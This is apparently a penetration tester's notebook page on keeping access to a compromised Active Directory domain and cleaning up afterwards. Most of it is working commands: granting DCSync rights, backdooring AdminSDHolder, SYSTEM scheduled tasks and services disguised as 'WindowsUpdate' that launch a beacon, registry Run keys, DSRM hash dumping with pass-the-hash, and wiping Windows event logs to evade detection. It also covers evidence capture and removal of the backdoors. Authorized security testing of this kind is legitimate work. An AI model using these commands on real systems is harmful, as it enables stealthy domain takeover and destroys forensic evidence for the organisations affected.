# 🚶 Persistence & 🧹 Proof Collection / Cleanup
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR] Mission Control
> You've compromised the domain. Now **maintain access** for future engagements and **document everything** for the report. Persistence must be stealthy; cleanup must be thorough.

---

## 🔒 Persistence Mechanisms

> [!CHECK] **DCSync Rights Persistence**
> - [ ] Grant DCSync privileges to a low-privileged account for future credential extraction.
> 
> > [!DANGER] Detection Risk
> > DCSync rights are **highly monitored**. Any account with `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` will trigger alerts in most SIEMs. Use only on accounts that already appear privileged.
> 
> > [!EXAMPLE] PowerShell (PowerView)
> > ```powershell
> > Add-ObjectAcl -TargetADSprefix 'DC=corp,DC=local' -PrincipalSamAccountName StealthUser -Rights DCSync
> > ```
> 
> > [!SUCCESS] Verification
> > ```powershell
> > Get-ObjectAcl -TargetADSprefix 'DC=corp,DC=local' -ResolveGUIDs | ?{$_.IdentityReference -like "*StealthUser*"}
> > ```

---

> [!CHECK] **AdminSDHolder Backdoor**
> - [ ] Plant a backdoor in AdminSDHolder to propagate persistence to all protected admin groups every 60 minutes.
> 
> > [!WARNING] Propagation Delay
> > AdminSDHolder changes take **60 minutes** to propagate to protected groups (Domain Admins, Enterprise Admins, etc.). The SDProp process runs automatically, but you can force it with:
> > ```powershell
> > Invoke-SDPropagator -showProgress
> > ```
> 
> > [!EXAMPLE] PowerShell (PowerView)
> > ```powershell
> > Add-ObjectAcl -TargetADSprefix 'CN=AdminSDHolder,CN=System,DC=corp,DC=local' -PrincipalSamAccountName StealthUser -Rights All
> > ```
> 
> > [!ATTENTION] Side Effect
> > Any account added to a protected group **after** this backdoor is planted will inherit the malicious ACL. Existing members are not affected until SDProp runs.

---

> [!CHECK] **Scheduled Tasks & Services**
> - [ ] Create persistent startup mechanisms using native Windows features.
> 
> > [!ATTENTION] Detection Vectors
> > - **Scheduled Tasks**: Visible in Task Scheduler, logged in Event ID 4698 (task creation).
> > - **Services**: Visible in `services.msc`, logged in Event ID 7045 (service installation).
> > - Both are **noisy** — use only when stealth is not a priority.
> 
> > [!EXAMPLE] CMD (Remote Execution)
> > ```cmd
> > :: Create a persistent startup task as SYSTEM
> > schtasks /create /s 10.10.10.10 /tn "WindowsUpdate" /tr "C:\temp\beacon.exe" /sc ONSTART /ru SYSTEM /f
> > 
> > :: Create a persistent Windows service
> > sc.exe \\10.10.10.10 create "LegitService" binPath= "C:\temp\beacon.exe" start= auto obj= "LocalSystem"
> > ```
> 
> > [!SUCCESS] Stealthier Alternative
> > Use **WMI Event Subscriptions** or **Registry Run Keys** for less noisy persistence:
> > ```cmd
> > reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v Update /t REG_SZ /d "C:\temp\beacon.exe" /f
> > ```

---

> [!CHECK] **DSRM Abuse**
> - [ ] Abuse Directory Services Restore Mode (DSRM) credentials to maintain local admin access on the DC.
> 
> > [!DANGER] Prerequisites
> > - Requires **local admin** on the Domain Controller to dump the DSRM hash.
> > - Requires **registry modification** to enable network logon for the DSRM account.
> > - DSRM password is **rarely changed** in most environments, making this a reliable backdoor.
> 
> > [!EXAMPLE] Step 1: Dump DSRM Hash (on DC)
> > ```powershell
> > # Extract DSRM hash (stored as local Administrator in SAM)
> > lsadump::sam
> > ```
> 
> > [!EXAMPLE] Step 2: Enable DSRM Network Logon (on DC)
> > ```powershell
> > # Allow DSRM admin to log in over the network (Value 2 = domain-wide auth)
> > New-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\" -Name DsrmAdminLogonBehavior -Value 2 -PropertyType DWORD
> > ```
> 
> > [!EXAMPLE] Step 3: Pass-the-Hash with DSRM Credentials
> > ```bash
> > # From attacker machine: authenticate as local Administrator on the DC using the DSRM hash
> > nxc smb 10.10.10.10 -u Administrator -H <DSRM_NTLM_HASH> -x "whoami"
> > ```
> 
> > [!SUCCESS] Why This Works
> > The DSRM account is a **local Administrator** on the DC. Once network logon is enabled, you can PtH to gain SYSTEM-level access without touching AD credentials.

---

## 🧹 Proof Collection & Cleanup

> [!CHECK] **Evidence Gathering**
> - [ ] Document all compromised credentials, access paths, and critical findings for the report.
> 
> > [!SUCCESS] What to Capture
> > - **Screenshots**: Proof of access (whoami, domain admin groups, sensitive files).
> > - **Credentials**: All hashes, tickets, and passwords obtained (store securely).
> > - **Attack Paths**: Document how you moved from initial access to domain compromise.
> > - **Misconfigurations**: List all vulnerabilities exploited (e.g., AS-REP roastable accounts, ADCS ESC1).
> 
> > [!EXAMPLE] Quick Evidence Commands
> > ```cmd
> > whoami /all > C:\temp\whoami.txt
> > net group "Domain Admins" /domain > C:\temp\da_members.txt
> > dir \\corp.local\SYSVOL\corp.local\Policies /s > C:\temp\sysvol_listing.txt
> > ```

---

> [!CHECK] **Artifact Cleanup**
> - [ ] Remove traces of your activity to avoid detection and maintain operational security.
> 
> > [!WARNING] Cleanup Checklist
> > - [ ] **Event Logs**: Clear Security, System, and Application logs (requires admin).
> > - [ ] **Temp Files**: Delete payloads, scripts, and tools from `C:\temp`, `%TEMP%`, and other staging directories.
> > - [ ] **Registry Keys**: Remove any Run keys, service entries, or scheduled task registry artifacts.
> > - [ ] **Network Shares**: Delete any files uploaded to SYSVOL, NETLOGON, or user shares.
> > - [ ] **Credentials**: Remove cached credentials, tickets, and hashes from memory (reboot if possible).
> 
> > [!EXAMPLE] Event Log Clearing (Windows)
> > ```cmd
> > wevtutil cl Security
> > wevtutil cl System
> > wevtutil cl Application
> > ```
> 
> > [!EXAMPLE] File Cleanup (CMD)
> > ```cmd
> > del /f /q C:\temp\*
> > del /f /q %TEMP%\*
> > ```

---

> [!CHECK] **Persistence Removal**
> - [ ] Remove all backdoors and persistence mechanisms planted during the engagement.
> 
> > [!ATTENTION] Reverse Every Change
> > - [ ] **DCSync Rights**: Remove malicious ACLs with `Remove-ObjectAcl`.
> > - [ ] **AdminSDHolder**: Restore original ACLs (use `dACL` backup if available).
> > - [ ] **Scheduled Tasks**: Delete tasks with `schtasks /delete /tn "TaskName" /f`.
> > - [ ] **Services**: Remove services with `sc.exe delete "ServiceName"`.
> > - [ ] **Registry Keys**: Delete Run keys and DSRM logon behavior changes.
> 
> > [!EXAMPLE] Remove DCSync Rights
> > ```powershell
> > Remove-ObjectAcl -TargetADSprefix 'DC=corp,DC=local' -PrincipalSamAccountName StealthUser -Rights DCSync
> > ```
> 
> > [!EXAMPLE] Remove Scheduled Task
> > ```cmd
> > schtasks /delete /tn "WindowsUpdate" /f
> > ```
> 
> > [!EXAMPLE] Remove Service
> > ```cmd
> > sc.exe delete "LegitService"
> > ```
> 
> > [!EXAMPLE] Restore DSRM Logon Behavior
> > ```powershell
> > Remove-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\" -Name DsrmAdminLogonBehavior
> > ```

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

